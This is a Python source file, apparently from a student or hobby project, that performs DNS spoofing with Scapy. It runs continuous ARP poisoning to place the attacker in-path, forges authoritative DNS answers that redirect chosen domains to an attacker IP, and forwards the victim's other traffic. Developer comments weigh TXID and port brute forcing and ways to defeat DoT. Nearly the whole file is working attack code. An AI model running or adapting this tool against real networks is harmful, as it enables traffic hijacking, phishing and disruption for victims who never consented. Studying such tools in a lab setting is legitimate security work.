import threading

from scapy.all import *

import arp_poisoning

# Here is a part of what i think during development. Those are just notes and they might
# not actually be correct. This is so that i dont forget what i was thinking
#
# At first glance I am a bit lot with how i should do this. A few problems:
# Q1: How often does the victim use normal DNS - no DoT and no DNSSEC, and what do do?
# A1: It depends on how own the DNS implementaion is: a) if no sport randomization then
# it is kind of reasonable to brute force the 16 bit TXID. To make things faster
# i shouldnt sample one TXID at a time but i should generate all of them at once
# to save time when generating the fake responses since I am in a race with the real
# response. b) If there is port randomization then brute formcing 32 bits is kind of
# impossible with the small timeframe that i have to send the forged request.
#
# Note, DNSSEC eliminates the possibility for forged response. This tool will
# not consider cases where DNSSEC is enabled.
# Note, DoT stops me from doing MitM attack first such as ARP poisoning to get the
# sport and the TXID. If no DoT then the DNS spoofing is trivial I just need to do
# ARP poisoning and redirect the traffic to the DNS server from the victim to me and
# become something like a proxy. To keep things simple I will do the DNS spoofing
# without redirecting the other trafic back to the DNS server and vice versa. In this
# way I will also be attacking the availability depite it not being intentional.
# If on the same network it is reasonable to assume thet the DHCP gave us the same
# DNS server IP so i can use the one that I have.
#
# It is assumed that the attacker is off-path
#
# In the worst case i have to know the sport and TXID of the victim's request.
# For now assume no DoT
#
# To become in-path i will use the ARP poisoning to make myself the DNS server
#
#
# Actually since I am using ARP poisoning to perform MitM attack the victim cant access
# the actual DNS server so i have the TTL time to brute force the port and the TXID
# since I dont have to race with the DNS server response. Test how long it takes.
# In this way i can beat the DoT. ofc assuming no rate limiting and IDS alerts are
# not important.

# Here i send the DNS resolution for IPv4 since i am sending an A record. Can also send
# AAAA records for IPv6 but imo it is find if it stays at only A records.
# TODO: implement a way for the user to specify only which domains to spoof.
# I made a good explanation of what i plan to do in the README.md of the project.
# There i just forward the DoT packets without considering them. FOR NOW.
# If i have more time i will implement the brute force but no guarentees.


# Now i understand that the way i used to get the dns IP is not really good because
# on systems with systemd it gives some loopback stub that isnt really the dns. Instead
# now ask the OS directly for the ip with resolvectl dns.
def dns_callback(
    packet,
    ip_to_redirect_to,
    victim_IP,
    spoof_list,
    who_i_pretend_to_be_IP,
    victim_MAC,
    who_i_pretend_to_be_MAC,
    my_MAC,
):
    if (
        packet.haslayer(DNS)
        and packet[DNS].qr == 0
        and packet[IP].src == victim_IP
        # Actually the DNS queries are formatted with dot at the end to signify root dns
        and packet[DNS].qd.qname.decode().rstrip('.') in spoof_list
    ):
        query = packet[DNS]

        response = (
            IP(src=packet[IP].dst, dst=packet[IP].src)
            / UDP(sport=53, dport=packet[UDP].sport)
            / DNS(
                id=query.id,
                qr=1,
                aa=1,
                ra=1,
                rd=query.rd,
                qd=query.qd,
                an=DNSRR(
                    rrname=query.qd.qname, type="A", ttl=300, rdata=ip_to_redirect_to
                ),
            )
        )

        send(response, verbose=False)
        print("DNS response sent!")
    # In theory performing DNS spoofing does not require keeping traffic of packets
    # however in reality why would you need to do DNS spoofing if the victim cant 
    # access the malicious IP you have him
    else:
        packet[IP].src = victim_IP
        packet[Ether].src = my_MAC
        packet[Ether].dst = who_i_pretend_to_be_MAC

        # Del them so that scapy can recombute them becuase i am changing things
        # and they are stale
        del packet[IP].len
        del packet[IP].chksum
        del packet[UDP].len
        del packet[UDP].chksum

        # Need to use sendp to not ignore that Ether layer.
        sendp(packet, verbose=False)


# This works only if no DoT and no DNSSEC.
# Also i should be careful with the input for who i pretend to be in the arp poisoning
# since the DNS Server who i pretend to be may or may not be inLAN.
# inLAN: I have to pretend to be the DNS server
# outLAN: I have to pretend to be the gateway and then i have to redirect the outgoing
# traffic which i want to permit. If i dont formard the things the victim will never be
# able to access the poisoned ip. So i have to forward some of the trafic to the actual
# gateway.
def dns_spoofing(dns_conf):
    # Poison continuously in the background.
    # Force indefinite rounds so the victim's ARP cache stays poisoned for the whole capture.
    arp_conf = dict(dns_conf["arp_conf"])
    # Just in case it gets somehow set to anything besides -1
    arp_conf["num_rounds"] = -1

    poisoner = threading.Thread(
        target=arp_poisoning.arp_attack,
        args=(arp_conf,),
        # die automatically when the main thread exits
        daemon=True,
    )
    poisoner.start()

    # Apparently this also sniffs the packets i send so i get an inf sniffing if packets
    # I send so i need to handle it to not flood the network.
    sniff(
        filter=f"udp port 53 and ether src {dns_conf['victim_MAC']}",
        prn=lambda packet: dns_callback(
            packet,
            dns_conf["ip_to_redirect_to"],
            dns_conf["victim_IP"],
            dns_conf["spoof_list"],
            dns_conf["who_i_pretend_to_be_IP"],
            dns_conf["victim_MAC"],
            dns_conf["who_i_pretend_to_be_MAC"],
            dns_conf["my_MAC"],
        ),
        store=0,
    )
